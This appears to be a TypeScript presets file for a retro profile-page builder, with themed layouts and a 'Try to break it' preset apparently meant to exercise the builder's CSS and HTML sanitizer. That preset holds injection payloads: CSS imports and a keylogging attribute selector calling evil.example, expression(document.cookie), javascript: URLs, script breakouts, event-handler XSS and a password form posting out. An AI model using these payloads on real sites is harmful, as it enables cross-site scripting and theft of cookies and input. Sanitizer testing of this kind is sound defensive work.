import type { Layout } from "../src/model.js";

const classicBoxes = (extra: Partial<Layout> = {}): Layout => ({
  version: 1,
  theme: {},
  containers: [
    { id: "me", type: "header", placement: { column: "full" } },
    { id: "song", type: "music-player", props: { track: "media:song", song: "Helena", artist: "My Chemical Romance", autoplay: true } },
    { id: "contact", type: "contact" },
    { id: "likes", type: "interests", props: { general: "drawing on my converse, staying up way too late", music: "MCR, Taking Back Sunday, The Used, Brand New", movies: "Donnie Darko, Napoleon Dynamite", books: "Perks of Being a Wallflower" } },
    {
      id: "elsewhere",
      type: "links",
      props: {
        items: [
          { label: "my art blog", url: "https://example.org/art" },
          { label: "my zine", url: "https://example.org/zine" },
          { label: "buy my stickers!!", url: "https://bit.ly/stickershop" },
          { label: "tip jar", url: "https://ko-fi.com/xxemokidxx" },
        ],
      },
    },
    {
      id: "about",
      type: "blurbs",
      placement: { column: "right" },
      props: {
        aboutMe:
          '<p>hi!! im <b>xXEmoKidXx</b> <blink>rawr</blink></p><p>i like drawing, my friends, and screaming along in the car. <font color="#ff66cc">pink is my fav color</font> obviously.</p><p><img src="media:glitter" width="60"> <a href="https://example.org/zine">read my zine</a></p>',
        meet: "<marquee>anyone who knows every word to three cheers for sweet revenge</marquee>",
      },
    },
    { id: "video", type: "embed", placement: { column: "right" }, props: { provider: "youtube", id: "dQw4w9WgXcQ", label: "Click to play my fav video" } },
    { id: "friends", type: "top8", placement: { column: "right" } },
    { id: "wall", type: "comments", placement: { column: "right" }, props: { count: 4 } },
  ],
  ...extra,
});

export const PRESETS: Record<string, { label: string; layout: Layout }> = {
  emo: {
    label: "Scene kid, 2006",
    layout: classicBoxes({
      theme: { bg: "#000", text: "#ddd", link: "#ff66cc", "box-bg": "#111", "box-border": "#ff66cc", "title-bg": "#330033", "label-bg": "#2a0022", accent: "#ff66cc" },
      css: `/* Normal CSS works. So do a few friendly shortcuts. */
body {
  background: #000 url(media:stars);
}

.box {
  rounded: 6px;              /* shortcut for border-radius */
  box-glow: #ff66cc;         /* soft glow around boxes */
}

.box > .title {
  font-family: "Comic Sans MS", cursive;
  text-glow: #ff66cc;
}

/* Box types work as selectors: top8, blurbs, music-player... */
top8 .friend img {
  border: 2px dashed #ff66cc;
  border-radius: 50%;
}

/* And every box you add has an id you can style: #song, #about... */
#song {
  glitter: url(media:glitter);
}

#song .song {
  color: #fff;
  font-size: 16px;
  blink: on;
}

.profile-info .name {
  rainbow-text: on;
  font-size: 32px;
}

@media (max-width: 640px) {
  .profile-info .name { font-size: 24px; }
}
`,
    }),
  },
  plain: {
    label: "No CSS (default look)",
    layout: classicBoxes({ css: "" }),
  },
  grid: {
    label: "Drag-and-drop grid",
    layout: {
      version: 1,
      canvas: { mode: "grid", columns: 12, rowHeight: 40, width: 960 },
      theme: { bg: "#e8f4ff", "box-border": "#33ccff", "title-bg": "#33ccff", link: "#0066cc" },
      containers: [
        { id: "me", type: "header", placement: { col: 1, row: 1, colSpan: 7, rowSpan: 4 } },
        { id: "song", type: "music-player", placement: { col: 8, row: 1, colSpan: 5, rowSpan: 3 }, props: { track: "media:song", song: "Sugar, We're Goin Down", artist: "Fall Out Boy" }, style: { "background-image": "url(media:glitter-blue)", color: "#fff" } },
        {
          id: "row",
          type: "group",
          placement: { col: 1, row: 5, colSpan: 12, rowSpan: 4 },
          props: { direction: "row", gap: 8 },
          children: [
            { id: "now", type: "box", title: "Currently", props: { html: "<p><b>Listening:</b> FOB on repeat<br><b>Reading:</b> Hitchhiker's Guide<br><b>Eating:</b> cold pizza</p>" }, style: { flex: "1" } },
            { id: "quote", type: "box", title: "Quote of the day", props: { html: "<blockquote><i>don't panic.</i></blockquote>" }, style: { flex: "1", transform: "rotate(-1.5deg)" } },
            { id: "pic", type: "image", title: "me + the band", props: { src: "media:me", alt: "me" }, style: { flex: "0 0 160px" } },
          ],
        },
        { id: "friends", type: "top8", placement: { col: 1, row: 9, colSpan: 8, rowSpan: 6 } },
        { id: "ticker", type: "marquee", placement: { col: 9, row: 9, colSpan: 4, rowSpan: 1 }, props: { text: "thanks 4 the add!!! ~*~ pc4pc ~*~", speed: 4 } },
        { id: "wall", type: "comments", placement: { col: 9, row: 10, colSpan: 4, rowSpan: 5 }, props: { count: 2 } },
      ],
      css: `/* Grid mode is what a drag-and-drop editor writes:
   each box has a placement and an optional style map.
   You can still add CSS on top. */
.box { border-width: 2px; rounded: 10px; }
#quote { background: #fffbe6; }
`,
    },
  },
  attack: {
    label: "Try to break it",
    layout: classicBoxes({
      css: `/* Every rule below is an attack. Check the Messages tab. */
@import url(https://evil.example/steal.css);
body { background: url(javascript:alert(1)); }
.box { behavior: url(https://evil.example/x.htc); }
.box { width: expression(alert(document.cookie)); }
.box { background: u\\72l(https://evil.example/escaped.png); }
.box { --x: url(https://tracker.example/pixel.gif); background-image: var(--x); }
p::after { content: "</style><script>alert(1)</script>"; }
input[value^="a"] { background: url(https://evil.example/keylog?a); }
.box .title { color: hotpink; }   /* this one is fine and stays */
`,
      containers: [
        { id: "about", type: "blurbs", props: {
          aboutMe: '<img src=x onerror="alert(1)"><script>alert(1)</script><iframe src="https://evil.example"></iframe><a href="javascript:alert(1)">click me</a><form action="https://evil.example"><input name=pw></form><p style="color:red;background:url(https://tracker.example/p.gif)">still styled, image copied</p>',
          meet: '<a href="https://bit.ly/stickershop">shortened store link</a> and <a href="https://example.org/art">a normal link</a>',
        } },
        { id: "video", type: "embed", props: { provider: "youtube", id: 'x" onload="alert(1)' } },
        { id: "Bad Id!", type: "box" },
      ],
    }),
  },
};
